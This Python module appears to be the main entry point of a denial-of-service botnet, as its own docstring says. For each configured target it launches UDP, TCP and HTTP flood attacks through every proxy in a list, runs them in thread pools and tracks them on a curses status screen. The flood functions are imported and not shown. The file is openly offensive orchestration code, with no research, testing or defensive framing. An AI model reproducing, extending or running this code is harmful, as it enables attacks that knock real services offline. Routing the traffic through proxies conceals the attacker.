import sys
import os
import concurrent.futures
import threading
import curses
from .config import load_config, get_proxies
from .attack import udp_attack, tcp_attack, http_attack
from .ui import BotnetUI

def run_botnet():
    """Main entry point that orchestrates the botnet and UI."""
    cfg = load_config()
    proxies = get_proxies(cfg)

    # Thread pools for each protocol
    udp_pool = concurrent.futures.ThreadPoolExecutor(max_workers=cfg["threads"]["udp"])
    tcp_pool = concurrent.futures.ThreadPoolExecutor(max_workers=cfg["threads"]["tcp"])
    http_pool = concurrent.futures.ThreadPoolExecutor(max_workers=cfg["threads"]["http"])

    # Shared counters for UI
    running_attacks = 0
    lock = threading.Lock()

    def get_stats():
        """Callback for the UI to obtain current stats."""
        with lock:
            return (len(proxies), len(cfg["targets"]), running_attacks)

    # Start UI thread
    ui_thread = threading.Thread(
        target=lambda: curses.wrapper(lambda stdscr: BotnetUI(stdscr, get_stats).run()),
        daemon=True,
    )
    ui_thread.start()

    futures = []

    # Iterate over targets and launch attacks
    for target in cfg["targets"]:
        ip = target["ip"]
        data = target["data"]

        # UDP
        for proxy in proxies:
            with lock:
                running_attacks += 1
            futures.append(
                udp_pool.submit(
                    udp_attack,
                    ip,
                    target["udp_port"],
                    data,
                    proxy,
                )
            )

        # TCP
        for proxy in proxies:
            with lock:
                running_attacks += 1
            futures.append(
                tcp_pool.submit(
                    tcp_attack,
                    ip,
                    target["tcp_port"],
                    data,
                    proxy,
                )
            )

        # HTTP
        for proxy in proxies:
            with lock:
                running_attacks += 1
            futures.append(
                http_pool.submit(
                    http_attack,
                    ip,
                    target["http_port"],
                    data,
                    proxy,
                )
            )

    # Wait for all to finish
    for f in concurrent.futures.as_completed(futures):
        try:
            f.result()
            with lock:
                running_attacks -= 1
        except Exception as e:
            print(f"Error: {e}")

    # Wait for UI thread to finish before exiting
    ui_thread.join()

if __name__ == "__main__":
    run_botnet()